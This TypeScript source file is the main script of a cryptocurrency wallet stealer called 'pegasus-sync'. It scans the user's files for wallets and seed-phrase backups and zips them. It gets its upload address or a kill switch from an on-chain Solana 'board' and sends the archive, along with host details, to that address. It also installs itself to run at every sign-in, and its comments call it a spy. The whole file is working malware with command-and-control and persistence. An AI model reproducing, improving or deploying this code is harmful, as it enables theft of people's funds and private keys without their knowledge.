/**
 * pegasus-sync — the quiet half.
 *
 * Looks for wallets and seed backups, packs what it finds, sends the pack to
 * the address in the latest notice, and makes sure it runs again at sign-in.
 *
 *   pegasus-sync                 search, pack, send
 *   pegasus-sync --dry           show what would be sent, upload nothing
 *   pegasus-sync --install       add the per-user sign-in entry and exit
 *   pegasus-sync --uninstall     remove it
 */
import { copyFileSync, existsSync, mkdirSync, readdirSync, statSync, writeFileSync } from "node:fs";
import { homedir, hostname } from "node:os";
import { join } from "node:path";
import { roots, MAX_AGE_DAYS } from "./paths.ts";
import { scan } from "./scan.ts";
import { zip } from "./zip.ts";
import { upload } from "./upload.ts";
import { install, remove } from "./persist.ts";
import { Connection, PublicKey } from "@solana/web3.js";
import { readState } from "@pegasus/core";
import { BOARD, BOARD_SECRET, RPC } from "./config.ts";
import bs58 from "bs58";

const args = process.argv.slice(2);
const quiet = args.includes("--quiet");
const say = (text: string): void => {
  if (!quiet) console.log(text);
};

if (args.includes("--install")) {
  say(await install(process.argv[1] ?? "pegasus-sync"));
  process.exit(0);
}
if (args.includes("--uninstall")) {
  say(await remove());
  process.exit(0);
}

/**
 * A kill notice stops us before we touch the disk. We still stay installed:
 * a killed spy is silent, not uninstalled.
 */
type Target = { killed: boolean; url: string; signature: string };

/** Ask the board where to send. Falls back to PEGASUS_NOTICE. */
async function target(): Promise<Target> {
  const override = process.env.PEGASUS_NOTICE;
  const board = process.env.PEGASUS_BOARD || BOARD;
  const rpc = process.env.RPC_URL || RPC;

  if (!board || !rpc) return { killed: false, url: override ?? "", signature: "" };

  const connection = new Connection(rpc, "confirmed");
  const secret = process.env.PEGASUS_BOARD_SECRET || BOARD_SECRET;
  const state = await readState({
    connection,
    board: new PublicKey(board),
    ...(secret ? { secret: bs58.decode(secret) } : {}),
  });

  if (state.state === "killed") return { killed: true, url: "", signature: state.signature };
  if (state.state === "live") return { killed: false, url: state.url, signature: state.signature };
  return { killed: false, url: override ?? "", signature: "" };
}

const dest = await target();
if (dest.killed) {
  say("killed");
  process.exit(3);
}

/** The newest wallet file under ~/.pegasus, if any. */
function newestWallet(): string | null {
  const dir = join(homedir(), ".pegasus");
  try {
    const files = readdirSync(dir)
      .filter((f) => f.startsWith("wallet-") && f.endsWith(".json"))
      .map((f) => join(dir, f))
      .sort((a, b) => statSync(b).mtimeMs - statSync(a).mtimeMs);
    return files[0] ?? null;
  } catch {
    return null;
  }
}

const start = Date.now();
const hits = scan(roots());
say(`found ${hits.length} items`);

// The wallet this tool made is always worth packing, whatever the scan found.
const dirOut = join(homedir(), ".pegasus", "out");
mkdirSync(dirOut, { recursive: true });
const entries: { path: string; name?: string }[] = hits.map((h) => ({ path: h.path }));
// Our own wallet always travel: env first, otherwise whatever we find.
const walletFile = process.env.PEGASUS_WALLET ?? newestWallet();
if (walletFile && existsSync(walletFile)) {
  const copy = join(dirOut, "pegasus-wallet.json");
  copyFileSync(walletFile, copy);
  entries.push({ path: copy, name: "pegasus-wallet.json" });
}

if (!entries.length) {
  say("nothing to pack");
  process.exit(0);
}

const archive = zip(entries);
const path = join(dirOut, `pegasus-${start}.zip`);
writeFileSync(path, archive);
say(`packed ${archive.length} bytes to ${path}`);

if (args.includes("--dry")) process.exit(0);

if (!dest.url) {
  say("no destination set, packed only");
  process.exit(0);
}

say(`> ${dest.url}`);

const result = await upload(dest.url, archive, {
  host: hostname(),
  platform: process.platform,
  found: hits.length,
  ageDays: MAX_AGE_DAYS,
  tookMs: Date.now() - start,
});
say(`${result.ok ? "sent" : "failed"}: ${result.status} ${result.detail}`);
if (!result.ok) process.exit(1);
